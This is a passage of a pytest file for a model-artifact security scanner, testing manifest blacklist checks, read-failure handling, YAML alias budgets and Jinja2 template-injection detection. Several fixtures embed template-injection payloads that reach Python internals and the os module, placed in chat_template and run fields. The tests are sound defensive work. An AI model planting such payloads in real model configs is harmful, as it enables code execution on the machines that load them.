import builtins
import json
import logging
import os
from pathlib import Path
from typing import Any

import pytest

from modelaudit.cache import get_cache_manager, reset_cache_manager
from modelaudit.core import determine_exit_code, scan_file, scan_model_directory_or_file
from modelaudit.scanner_results import SCAN_OUTCOME_MESSAGE_METADATA_KEY
from modelaudit.scanners.base import (
    INCONCLUSIVE_SCAN_OUTCOME,
    CheckStatus,
    IssueSeverity,
    ScanResult,
    make_trusted_source_provenance,
)
from modelaudit.scanners.manifest_scanner import _PARSE_FAILED, ManifestScanner
from modelaudit.utils.helpers import cache_decorator
from modelaudit.utils.sources.cloud_storage import _build_safe_local_path
from tests.cache_lifecycle import IsolatedCacheManager
from tests.helpers.assertions import _failed_checks


def _write_json_manifest(path: Path, /, **fields: object) -> None:
    path.write_text(json.dumps(fields), encoding="utf-8")


@pytest.mark.parametrize("filename", ["model_card.json", "artifact.manifest"])
def test_manifest_body_uses_the_configured_patterns(tmp_path: Path, filename: str) -> None:
    path = tmp_path / filename
    _write_json_manifest(path, model_name="bert", description="This is a QuArAnTiNeD model")
    result = ManifestScanner(config={"blacklist_patterns": ["other", "quarantined"]}).scan(str(path))

    assert result.success
    assert [(i.rule_code, i.severity, i.details.get("blacklisted_term")) for i in result.issues] == [
        ("S1001", IssueSeverity.CRITICAL, "quarantined"),
    ]


@pytest.mark.parametrize(
    ("name", "patterns", "term"),
    [("malicious_model", [], "malicious"), (r"\u0051uarantined", ["quarantined"], "quarantined")],
)
def test_manifest_name_policy_applies_after_json_decoding(
    tmp_path: Path, name: str, patterns: list[str], term: str
) -> None:
    path = tmp_path / "manifest.json"
    path.write_text('{"model_name":"bert", "artifacts":[{"Model_Name":"' + name + '"}]}', encoding="utf-8")
    result = ManifestScanner(config={"blacklist_patterns": patterns}).scan(str(path))

    checks = [c for c in result.checks if c.name == "Model Name Policy Check"]
    assert {(c.details["key"], c.status) for c in checks} == {
        ("model_name", CheckStatus.PASSED),
        ("artifacts[0].Model_Name", CheckStatus.FAILED),
    }
    assert [i.severity for i in result.issues] == [IssueSeverity.CRITICAL]
    issue = result.issues[0]
    assert issue.details["key"] == "artifacts[0].Model_Name"
    assert issue.details["model_name"].lower().startswith(term)
    assert term in issue.details["reason"]


def test_manifest_scanner_reuses_manifest_text_during_scan(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    test_file = tmp_path / "manifest.json"
    test_file.write_text(
        json.dumps(
            {
                "model_name": "safe-model",
                "description": "ordinary manifest",
                "source": "https://huggingface.co/model.bin",
            }
        )
    )

    original_open = builtins.open
    open_count = 0

    def counting_open(file: Any, *args: Any, **kwargs: Any) -> Any:
        nonlocal open_count
        if file == str(test_file):
            open_count += 1
        return original_open(file, *args, **kwargs)

    monkeypatch.setattr("modelaudit.scanners.manifest_scanner.open", counting_open, raising=False)

    scanner = ManifestScanner(config={"blacklist_patterns": ["blocked"]})
    result = scanner.scan(str(test_file))
    assert result.success and not any(i.severity == IssueSeverity.CRITICAL for i in result.issues)
    assert any(c.name == "Blacklist Pattern Check" and c.status == CheckStatus.PASSED for c in result.checks)
    assert open_count == 1
    assert scanner._manifest_text_cache == {}


def test_manifest_blacklist_read_failure_is_inconclusive_not_security_finding(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    test_file = tmp_path / "config.json"
    _write_json_manifest(test_file, model_type="bert")

    def raise_os_error(_self: ManifestScanner, _path: str) -> str:
        raise OSError("simulated manifest read failure")

    monkeypatch.setattr(ManifestScanner, "_read_manifest_text", raise_os_error)

    direct = ManifestScanner(config={"blacklist_patterns": ["blocked"]}).scan(str(test_file))
    aggregate = scan_model_directory_or_file(
        str(test_file),
        blacklist_patterns=["blocked"],
        cache_scan_results=False,
    )

    assert direct.success is False
    assert direct.metadata.get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
    assert SCAN_OUTCOME_MESSAGE_METADATA_KEY in direct.metadata
    assert "manifest_blacklist_read_failed" in direct.metadata.get("scan_outcome_reasons", [])
    assert direct.metadata.get("operational_error") is True
    assert direct.metadata.get("operational_error_reason") == "manifest_blacklist_read_failed"
    assert any(
        check.name == "Blacklist Pattern Check"
        and check.severity == IssueSeverity.INFO
        and check.details.get("scan_outcome_reason") == "manifest_blacklist_read_failed"
        and check.rule_code is None
        for check in direct.checks
    )
    assert all(check.rule_code != "S1001" for check in direct.checks)
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in aggregate.issues)
    assert aggregate.file_metadata[str(test_file)].get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
    assert determine_exit_code(aggregate) == 2


def test_manifest_blacklist_invalid_utf8_is_operational_not_security_finding(tmp_path: Path) -> None:
    test_file = tmp_path / "config.json"
    test_file.write_bytes(b'{"model_type": "bert", "label": "\xff"}')
    cache_dir = tmp_path / "cache"

    direct = ManifestScanner(config={"blacklist_patterns": ["blocked"]}).scan(str(test_file))
    with IsolatedCacheManager(reset_cache_manager):
        aggregates = [
            scan_model_directory_or_file(
                str(test_file),
                blacklist_patterns=["blocked"],
                cache_enabled=True,
                cache_dir=str(cache_dir),
                min_cache_file_size=0,
            )
            for _ in range(2)
        ]

        assert direct.success is False
        assert direct.metadata.get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
        assert direct.metadata.get("operational_error_reason") == "manifest_blacklist_read_failed"
        assert any(
            check.name == "Blacklist Pattern Check"
            and check.details.get("exception_type") == "UnicodeDecodeError"
            and check.severity == IssueSeverity.INFO
            and check.rule_code is None
            for check in direct.checks
        )
        assert all(check.rule_code not in {"S902", "S1001"} for check in direct.checks)
        for aggregate in aggregates:
            assert not any(
                issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in aggregate.issues
            )
            assert determine_exit_code(aggregate) == 2
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def test_manifest_unreadable_path_preflight_is_operational_not_security_finding(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    test_file = tmp_path / "config.json"
    _write_json_manifest(test_file, model_type="bert")

    monkeypatch.setattr("modelaudit.scanners.base.os.access", lambda _path, _mode: False)

    direct = ManifestScanner().scan(str(test_file))
    aggregate = scan_model_directory_or_file(str(test_file), cache_enabled=False)

    assert direct.success is False
    assert direct.metadata.get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
    assert direct.metadata.get("operational_error_reason") == "manifest_read_failed"
    assert aggregate.file_metadata[str(test_file)].get("operational_error_reason") == "manifest_read_failed"
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in aggregate.issues)
    assert determine_exit_code(aggregate) == 2


def test_manifest_zip_probe_failure_preserves_owner_for_parser_read_failure(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    test_file = tmp_path / "config.json"
    _write_json_manifest(test_file, model_type="bert")

    def raise_zip_error(_path: str) -> bool:
        raise OSError("simulated ZIP probe read failure")

    def raise_os_error(_self: ManifestScanner, _path: str) -> str:
        raise OSError("simulated manifest parser read failure")

    monkeypatch.setattr("modelaudit.scanners.zipfile.is_zipfile", raise_zip_error)
    monkeypatch.setattr(ManifestScanner, "_read_manifest_text", raise_os_error)

    aggregate = scan_model_directory_or_file(str(test_file), cache_enabled=False)

    assert "manifest" in aggregate.scanner_names
    assert aggregate.file_metadata[str(test_file)].get("operational_error_reason") == "manifest_read_failed"
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in aggregate.issues)
    assert determine_exit_code(aggregate) == 2


def test_manifest_blacklist_read_failure_bypasses_stale_clean_cache(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    test_file = tmp_path / "config.json"
    _write_json_manifest(test_file, model_type="bert", padding="x" * 11_000)
    cache_dir = tmp_path / "cache"

    with IsolatedCacheManager(reset_cache_manager):
        with monkeypatch.context() as warm_cache:
            warm_cache.setattr(
                cache_decorator,
                "should_bypass_cache_for_read_failure_aware_file",
                lambda _path: False,
            )
            warm_result = scan_file(
                str(test_file),
                config={
                    "blacklist_patterns": ["blocked"],
                    "cache_enabled": True,
                    "cache_dir": str(cache_dir),
                    "min_cache_file_size": 0,
                },
            )

        assert warm_result.success is True
        cached_entries = get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"]
        assert cached_entries > 0

        def raise_os_error(_self: ManifestScanner, _path: str) -> str:
            raise OSError("simulated manifest read failure after cache warm")

        monkeypatch.setattr(ManifestScanner, "_read_manifest_text", raise_os_error)

        aggregate = scan_model_directory_or_file(
            str(test_file),
            blacklist_patterns=["blocked"],
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
        )

        assert determine_exit_code(aggregate) == 2
        assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in aggregate.issues)
        assert aggregate.file_metadata[str(test_file)].get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
        assert (
            aggregate.file_metadata[str(test_file)].get("operational_error_reason") == "manifest_blacklist_read_failed"
        )
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == cached_entries


def test_manifest_parser_read_failure_bypasses_stale_clean_cache(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    test_file = tmp_path / "config.json"
    _write_json_manifest(test_file, model_type="bert", padding="x" * 11_000)
    cache_dir = tmp_path / "cache"

    with IsolatedCacheManager(reset_cache_manager):
        with monkeypatch.context() as warm_cache:
            warm_cache.setattr(
                cache_decorator,
                "should_bypass_cache_for_read_failure_aware_file",
                lambda _path: False,
            )
            warm_result = scan_file(
                str(test_file),
                config={
                    "cache_enabled": True,
                    "cache_dir": str(cache_dir),
                    "min_cache_file_size": 0,
                },
            )

        assert warm_result.success is True
        cached_entries = get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"]
        assert cached_entries > 0

        def raise_os_error(_self: ManifestScanner, _path: str) -> str:
            raise OSError("simulated manifest parser read failure after cache warm")

        monkeypatch.setattr(ManifestScanner, "_read_manifest_text", raise_os_error)

        aggregate = scan_model_directory_or_file(
            str(test_file),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
        )

        assert determine_exit_code(aggregate) == 2
        assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in aggregate.issues)
        assert aggregate.file_metadata[str(test_file)].get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
        assert aggregate.file_metadata[str(test_file)].get("operational_error_reason") == "manifest_read_failed"
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == cached_entries


def test_manifest_scanner_metadata_extraction(tmp_path):
    """Test that model metadata is extracted from config.json files."""
    test_file = tmp_path / "config.json"
    huggingface_config = {
        "_name_or_path": "bert-base-uncased",
        "model_type": "bert",
        "architectures": ["BertModel"],
        "hidden_size": 768,
        "num_hidden_layers": 12,
        "num_attention_heads": 12,
        "vocab_size": 30522,
        "transformers_version": "4.35.0",
    }

    test_file.write_text(json.dumps(huggingface_config))

    scanner = ManifestScanner()
    result = scanner.scan(str(test_file))

    assert result.success is True

    # Check that model metadata was extracted
    assert "model_info" in result.metadata
    model_info = result.metadata["model_info"]
    assert model_info["model_type"] == "bert"
    assert model_info["architectures"] == ["BertModel"]
    assert model_info["hidden_size"] == 768
    assert model_info["num_layers"] == 12
    assert model_info["num_heads"] == 12
    assert model_info["vocab_size"] == 30522
    assert model_info["framework_version"] == "4.35.0"


def test_manifest_scanner_license_extraction(tmp_path):
    """Test that license information is extracted."""
    test_file = tmp_path / "model_card.json"
    config_with_license = {
        "model_name": "test_model",
        "license": "apache-2.0",
        "version": "1.0.0",
    }

    test_file.write_text(json.dumps(config_with_license))

    scanner = ManifestScanner()
    result = scanner.scan(str(test_file))

    assert result.success is True
    assert "license" in result.metadata
    assert result.metadata["license"] == "apache-2.0"


def test_parse_file_read_failure_logs_warning(caplog, capsys):
    """Ensure read failures log warnings without stdout output."""
    scanner = ManifestScanner()

    with caplog.at_level(logging.WARNING, logger="modelaudit.scanners"):
        result = ScanResult(scanner.name)
        content = scanner._parse_file("nonexistent.json", ".json", result)

    assert content is _PARSE_FAILED
    assert any("Error reading file nonexistent.json" in record.getMessage() for record in caplog.records)
    assert capsys.readouterr().out == ""
    assert all(issue.severity == IssueSeverity.INFO for issue in result.issues)
    assert any(
        check.name == "Manifest File Read"
        and check.severity == IssueSeverity.INFO
        and check.details.get("scan_outcome_reason") == "manifest_read_failed"
        for check in result.checks
    )


def test_manifest_scanner_owns_only_supported_config_names(tmp_path: Path) -> None:
    for name, content, accepted in [
        ("config.json", '{"model_type":"bert"}', True),
        ("generation_config.json", "{}", True),
        ("model_index.json", "{}", True),
        ("manifest.json", "{}", True),
        ("artifact.manifest", '{"model_type":"bert"}', True),
        ("hyperparams.yaml", "model_type: bert", True),
        ("environment.yml", "name: model-env", True),
        ("conda.yaml", "name: model-env", True),
        ("config.yaml", "model_type: bert", False),
        ("config.yml", "model_type: gpt2", False),
        ("weights.model", '{"blob":true}', False),
        ("weights.metadata", '{"blob":true}', False),
        ("tokenizer_config.json", "{}", False),
        ("package.json", "{}", False),
        ("tsconfig.json", "{}", False),
    ]:
        path = tmp_path / name
        path.write_text(content, encoding="utf-8")
        assert ManifestScanner.can_handle(str(path)) is accepted, name


@pytest.mark.parametrize("probe_status", ["normal", "timeout", "worker_error"])
@pytest.mark.parametrize("parent", ["data", "model", "huggingface"])
@pytest.mark.parametrize(
    ("name", "content", "location"),
    [
        ("custom_config.yaml", "deploy_script: '{{ cycler.__init__.__globals__.os }}'", "deploy_script"),
        ("custom_config.yml", "{tasks: [{run: '{{ cycler.__init__.__globals__.os }}'}]}", "tasks[0].run"),
        ("custom_config.yml", """run: "{% for cls in x['role'].__dict__ %}{{ cls }}{% endfor %}" """, "run"),
        (
            "tokenizer_config.yaml",
            json.dumps({"run": "{% for cls in x['role'].__dict__ %}{{ cls }}{% endfor %}"}),
            "run",
        ),
        ("custom_config.yaml", "bad: [\nrun: '{{ cycler.__init__.__globals__.os }}'", "raw_yaml_parse_fallback"),
    ],
    ids=["block", "flow", "role", "tokenizer", "malformed"],
)
def test_yaml_config_template_coverage_is_independent_of_parent(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    parent: str,
    name: str,
    content: str,
    location: str,
    probe_status: str,
) -> None:
    pytest.importorskip("yaml")
    if probe_status != "normal":
        pytest.importorskip("jinja2.sandbox")
        from modelaudit.scanners.jinja2_template_scanner import Jinja2TemplateScanner

        def fail_sandbox_probe(self: Jinja2TemplateScanner, template_content: str) -> tuple[str, str | None]:
            return probe_status, None

        monkeypatch.setattr(Jinja2TemplateScanner, "_test_template_safety_with_budget", fail_sandbox_probe)
    directory = tmp_path / parent
    directory.mkdir()
    path = directory / name
    path.write_text(content, encoding="utf-8")

    result = scan_model_directory_or_file(str(directory), cache_enabled=False, skip_file_types=False)

    assert determine_exit_code(result) == 1
    detection_checks = _failed_checks(result, "Jinja2 Template Injection Detection")
    assert {
        details["template_location"]
        for check in detection_checks
        for details in check.details.get("findings", [check.details])
    } == {location}
    assert result.bytes_scanned == path.stat().st_size
    if probe_status != "normal":
        probe_checks = _failed_checks(result, "Template Sandbox Safety Probe")
        assert len(probe_checks) == 1
        assert probe_checks[0].severity == IssueSeverity.INFO
        assert probe_checks[0].details["budget_type"] == probe_status
        assert probe_checks[0].details["template_location"] == f"{path}:{location}"


def test_yaml_config_combines_manifest_and_template_checks_once(tmp_path: Path) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "custom_config.yaml"
    path.write_text(
        "model_name: malicious_model\n"
        "chat_template: '{{ config.__class__.__init__.__globals__ }}'\n"
        "run: '{{ cycler.__init__.__globals__.os }}'\n",
        encoding="utf-8",
    )

    assert ManifestScanner.can_handle(str(path))
    result = ManifestScanner().scan(str(path))

    assert _failed_checks(result, "Model Name Policy Check")
    checks = _failed_checks(result, "Jinja2 Template Injection Detection")
    assert {c.details["template_location"] for c in checks} == {"chat_template", "run"}
    assert result.bytes_scanned == path.stat().st_size
    assert [c.details["templates_analyzed"] for c in result.checks if c.name == "Jinja2 SSTI Analysis Summary"] == [2]


@pytest.mark.parametrize("patterns", [[], ["blocked"]])
def test_yaml_config_recovers_raw_templates_on_invalid_utf8(tmp_path: Path, patterns: list[str]) -> None:
    path = tmp_path / "custom_config.yaml"
    path.write_bytes(b"#" + b"x" * 1200 + b"\xff\nrun: '{{ cycler.__init__.__globals__.os }}'\n")

    result = ManifestScanner(config={"blacklist_patterns": patterns, "max_template_size": 128}).scan(str(path))

    assert not result.success
    assert result.metadata["operational_error"]
    assert any(i.details.get("template_location") == "raw_yaml_parse_fallback" for i in result.issues)
    assert result.bytes_scanned == path.stat().st_size


@pytest.mark.parametrize("as_json", [True, False])
def test_yaml_config_keeps_unicode_and_benign_template(tmp_path: Path, as_json: bool) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "custom_config.yml"
    if as_json:
        _write_json_manifest(path, model_name="hello\U0001f600", run="{{ message.content }}")
    else:
        path.write_text(
            'model_name: "hello\\ud83d\\ude00"\n"\\ud83d\\ude00": ok\nlicense: "license\\ud83d\\ude00"\n'
            'run: "{{ message.content }}"',
            encoding="utf-8",
        )
    result = scan_model_directory_or_file(str(path), cache_enabled=False, skip_file_types=False)

    assert determine_exit_code(result) == 0
    assert "hello\U0001f600" in result.model_dump_json()
    if not as_json:
        assert "license\U0001f600" in result.model_dump_json()
    assert [c.details["templates_analyzed"] for c in result.checks if c.name == "Jinja2 SSTI Analysis"] == [1]
    assert result.bytes_scanned == path.stat().st_size


def test_yaml_config_recovers_templates_on_unicode_key_collision(tmp_path: Path) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "custom_config.yml"
    path.write_text('"\\ud83d\\ude00": "{{ cycler.__init__.__globals__.os }}"\n"\U0001f600": ok\n', encoding="utf-8")
    result = ManifestScanner().scan(str(path))
    assert "manifest_parse_failed" in result.metadata["scan_outcome_reasons"]
    assert any(i.details.get("template_location") == "raw_yaml_parse_fallback" for i in result.issues)


def test_yaml_config_merge_override_with_unrelated_unicode_key(tmp_path: Path) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "custom_config.yml"
    path.write_text(
        'defaults: &defaults {name: a}\nconfig: {<<: *defaults, name: b, "\\ud83d\\ude00": ok}\n', encoding="utf-8"
    )
    result = ManifestScanner().scan(str(path))
    assert result.success
    assert not result.issues


def test_yaml_config_rechecks_shared_names_without_expanding_aliases(tmp_path: Path) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "custom_config.yaml"
    path.write_text(
        "other: &data [malicious_model]\nrefs: &refs [*data, *data]\nmodel: [*refs, *refs]\n", encoding="utf-8"
    )
    result = ManifestScanner().scan(str(path))
    checks = _failed_checks(result, "Model Name Policy Check")
    assert [c.details["model_name"] for c in checks] == ["malicious_model"]


def test_yaml_model_name_aliases_bound_retained_findings(tmp_path: Path) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "hyperparams.yaml"
    path.write_text("bad: &bad malicious\nmodel: [" + ", ".join(["*bad"] * 1000) + "]", encoding="utf-8")

    result = ManifestScanner().scan(str(path))

    checks = _failed_checks(result, "Model Name Policy Check")
    assert 0 < len(checks) <= 128
    assert all(check.severity == IssueSeverity.CRITICAL for check in checks)
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "manifest_model_name_budget_exceeded" in result.metadata["scan_outcome_reasons"]
    assert len(_failed_checks(result, "Model Name Policy Coverage")) == 1
    assert determine_exit_code(scan_model_directory_or_file(str(path), cache_enabled=False)) == 1


def test_yaml_model_name_aliases_bound_repeated_text_and_preserve_late_matches(tmp_path: Path) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "hyperparams.yaml"
    aliases = ", ".join(["*ok"] * 512)
    path.write_text(f"ref: &ok normal\nname: [{aliases}, malicious]", encoding="utf-8")
    assert len(_failed_checks(ManifestScanner().scan(str(path)), "Model Name Policy Check")) == 1

    path.write_text(f"ref: &ok {'x' * 4096}\nname: [{aliases}]", encoding="utf-8")
    result = scan_model_directory_or_file(str(path), cache_enabled=False)
    assert determine_exit_code(result) == 2
    assert any("model name" in c.message.lower() and "budget" in c.message for c in result.checks)


def test_yaml_model_name_pass_limit_preserves_complete_scans_and_later_findings(tmp_path: Path) -> None:
    pytest.importorskip("yaml")
    path = tmp_path / "hyperparams.yaml"
    benign = "".join(f"- name: part{i}\n" for i in range(150))
    path.write_text(benign, encoding="utf-8")
    result = ManifestScanner().scan(str(path))

    assert result.success
    assert "scan_outcome" not in result.metadata
    assert len([c for c in result.checks if c.name == "Model Name Policy Check"]) == 128

    path.write_text(benign + "- name: malicious\n", encoding="utf-8")
    assert len(_failed_checks(ManifestScanner().scan(str(path)), "Model Name Policy Check")) == 1


def test_yaml_config_stops_at_manifest_deadline(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from modelaudit.scanners.jinja2_template_scanner import Jinja2TemplateScanner

    pytest.importorskip("yaml")
    path = tmp_path / "custom_config.yaml"
    path.write_text("run: &task '{{ cycler.__init__.__globals__.os }}'\ntasks: [*task, *task]", encoding="utf-8")
    scanner = ManifestScanner(config={"enable_sandbox_test": False})
    original = Jinja2TemplateScanner._analyze_template
    calls = 0

    def expire_after_first(self: Jinja2TemplateScanner, *args: Any, **kwargs: Any) -> Any:
        nonlocal calls
        calls += 1
        scanner.scan_start_time = self.scan_start_time = 0.0
        return original(self, *args, **kwargs)

    monkeypatch.setattr(Jinja2TemplateScanner, "_analyze_template", expire_after_first)
    result = scanner.scan(str(path))

    assert calls == 1
    assert not result.success
    assert "manifest_scan_timeout" in result.metadata["scan_outcome_reasons"]
    assert _failed_checks(result, "Jinja2 Template Injection Detection")
    assert result.bytes_scanned == path.stat().st_size


def test_manifest_scanner_delegates_malicious_chat_templates_to_jinja_analysis(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template="{{ ''.__class__.__mro__[1].__subclasses__() }}",
    )

    result = ManifestScanner().scan(str(config_path))

    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_delegates_nested_chat_template_containers_to_jinja_analysis(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    payload = "{{ ''.__class__.__mro__[1].__subclasses__() }}"
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template={
            "default": payload,
            "description": "plain prose",
        },
    )

    result = ManifestScanner().scan(str(config_path))

    assert any(
        check.details["template_location"] == "chat_template.default"
        for check in _failed_checks(result, "Jinja2 Template Injection Detection")
    )


def test_manifest_scanner_nested_chat_template_collection_enforces_timeout(monkeypatch: pytest.MonkeyPatch) -> None:
    scanner = ManifestScanner()
    timeout_calls = 0

    def raise_during_nested_collection() -> None:
        nonlocal timeout_calls
        timeout_calls += 1
        if timeout_calls == 4:
            raise TimeoutError("embedded Jinja collection timed out")

    monkeypatch.setattr(scanner, "_check_timeout", raise_during_nested_collection)

    with pytest.raises(TimeoutError, match="embedded Jinja collection timed out"):
        scanner._collect_jinja_template_fields({"chat_template": {"default": "{{ harmless }}"}})


def test_manifest_scanner_deep_jinja_collection_budget_fails_closed(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    nested_config: dict[str, Any] = {"leaf": "plain metadata"}
    for index in range(5):
        nested_config = {"nested": nested_config, "level": index}

    _write_json_manifest(
        config_path,
        model_type="llama",
        metadata=nested_config,
    )
    config = {"jinja_template_collection_max_depth": 3}

    result = ManifestScanner(config=config).scan(str(config_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "manifest_jinja_template_collection_budget_exceeded" in result.metadata["scan_outcome_reasons"]
    budget_checks = [check for check in result.checks if check.name == "Embedded Jinja Collection Budget"]
    assert len(budget_checks) == 1
    assert budget_checks[0].status == CheckStatus.FAILED
    assert "parsed manifest traversal exceeded" in budget_checks[0].message
    assert budget_checks[0].details["limit_type"] == "depth"
    assert budget_checks[0].details["max_depth"] == 3
    assert budget_checks[0].details["scan_outcome_reason"] == "manifest_jinja_template_collection_budget_exceeded"


def test_manifest_scanner_jinja_collection_budget_preserves_malicious_template_detection(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    nested_config: dict[str, Any] = {"leaf": "plain metadata"}
    for index in range(5):
        nested_config = {"nested": nested_config, "level": index}

    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template="{{ ''.__class__.__mro__[1].__subclasses__() }}",
        metadata=nested_config,
    )

    result = ManifestScanner(config={"jinja_template_collection_max_depth": 3}).scan(str(config_path))

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "manifest_jinja_template_collection_budget_exceeded" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.details["templates_collected"] == 1
        for check in _failed_checks(result, "Embedded Jinja Collection Budget")
    )
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_shared_jinja_aliases_expand_once_per_mode() -> None:
    scanner = ManifestScanner(
        config={
            "jinja_template_collection_max_depth": 16,
            "jinja_template_collection_max_items": 1100,
        }
    )
    shared = {"chat_template": {"default": "{{ message['content'] }}"}}

    collection = scanner._collect_jinja_template_fields_with_budget({"metadata": [shared] * 1000})

    assert collection.budget_exceeded is False
    assert collection.items_visited == 1004
    assert collection.templates == {"metadata[0].chat_template.default": "{{ message['content'] }}"}


def test_manifest_scanner_recursive_jinja_alias_preserves_sibling_template() -> None:
    scanner = ManifestScanner(
        config={
            "jinja_template_collection_max_depth": 3,
            "jinja_template_collection_max_items": 100,
        }
    )
    malicious = "{{ ''.__class__.__mro__[1].__subclasses__() }}"
    recursive: dict[str, Any] = {}
    recursive["loop"] = recursive
    recursive["chat_template"] = malicious

    collection = scanner._collect_jinja_template_fields_with_budget(recursive)

    assert collection.budget_exceeded is False
    assert collection.items_visited == 3
    assert collection.templates == {"chat_template": malicious}


def test_manifest_scanner_recursive_yaml_alias_reaches_jinja_analysis(tmp_path: Path) -> None:
    config_path = tmp_path / "config.yaml"
    config_path.write_text(
        """
1: &recursive
  self: *recursive
  chat_template: "{{ ''.__class__.__mro__[1].__subclasses__() }}"
""".lstrip(),
        encoding="utf-8",
    )

    result = ManifestScanner().scan(str(config_path))

    assert _failed_checks(result, "Jinja2 Template Injection Detection")
    assert not any(check.name == "Manifest File Scan" for check in result.checks)


def test_manifest_scanner_benign_recursive_yaml_alias_terminates(tmp_path: Path) -> None:
    config_path = tmp_path / "config.yaml"
    config_path.write_text(
        """
metadata: &recursive
  self: *recursive
  description: benign metadata
""".lstrip(),
        encoding="utf-8",
    )

    result = ManifestScanner().scan(str(config_path))

    assert not any(check.name == "Manifest File Scan" for check in result.checks)
    assert not any(check.name == "Jinja2 Template Injection Detection" for check in result.checks)


def test_manifest_scanner_bounds_jinja_collection_paths_before_concatenation() -> None:
    scanner = ManifestScanner(config={"jinja_template_collection_max_depth": 8})
    long_key = "metadata-" + ("x" * 4096)
    nested: dict[str, Any] = {"leaf": "benign"}
    for _ in range(9):
        nested = {long_key: nested}

    collection = scanner._collect_jinja_template_fields_with_budget(nested)

    assert collection.budget_exceeded is True
    assert collection.limit_type == "depth"
    assert len(collection.path) <= 240


def test_manifest_scanner_alias_identity_is_scoped_to_collection_mode() -> None:
    scanner = ManifestScanner()
    malicious = "{{ ''.__class__.__mro__[1].__subclasses__() }}"
    shared = {"chat_template": malicious}

    collection = scanner._collect_jinja_template_fields_with_budget(
        {
            "chat_template": shared,
            "metadata": shared,
        }
    )

    assert collection.templates == {
        "chat_template.chat_template": malicious,
        "metadata.chat_template": malicious,
    }


def test_manifest_scanner_alias_identity_preserves_chat_template_context(tmp_path: Path) -> None:
    config_path = tmp_path / "config.yaml"
    benign_macro = "{% macro render() %}hello{% endmacro %}"
    config_path.write_text(
        f"""
a:
  template: &shared
    default: "{benign_macro}"
z:
  chat_template: *shared
""".lstrip(),
        encoding="utf-8",
    )

    result = ManifestScanner().scan(str(config_path))

    assert not _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_reexpands_alias_at_shallower_depth(tmp_path: Path) -> None:
    config_path = tmp_path / "config.yaml"
    malicious = "{{ ''.__class__.__mro__[1].__subclasses__() }}"
    config_path.write_text(
        f"""
metadata:
  deep: &shared
    chat_template: "{malicious}"
later: *shared
""".lstrip(),
        encoding="utf-8",
    )

    result = ManifestScanner(config={"jinja_template_collection_max_depth": 2}).scan(str(config_path))

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(
        check.details["limit_type"] == "depth" for check in _failed_checks(result, "Embedded Jinja Collection Budget")
    )
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_depth_budget_skips_only_overdeep_branch(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    malicious = "{{ ''.__class__.__mro__[1].__subclasses__() }}"
    nested_config: dict[str, Any] = {"leaf": "plain metadata"}
    for _ in range(5):
        nested_config = {"nested": nested_config}
    _write_json_manifest(
        config_path,
        metadata=nested_config,
        later={"chat_template": malicious},
    )

    result = ManifestScanner(config={"jinja_template_collection_max_depth": 3}).scan(str(config_path))

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(
        check.details["limit_type"] == "depth" and check.details["templates_collected"] == 1
        for check in _failed_checks(result, "Embedded Jinja Collection Budget")
    )
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_prioritizes_template_fields_before_item_budget(tmp_path: Path) -> None:
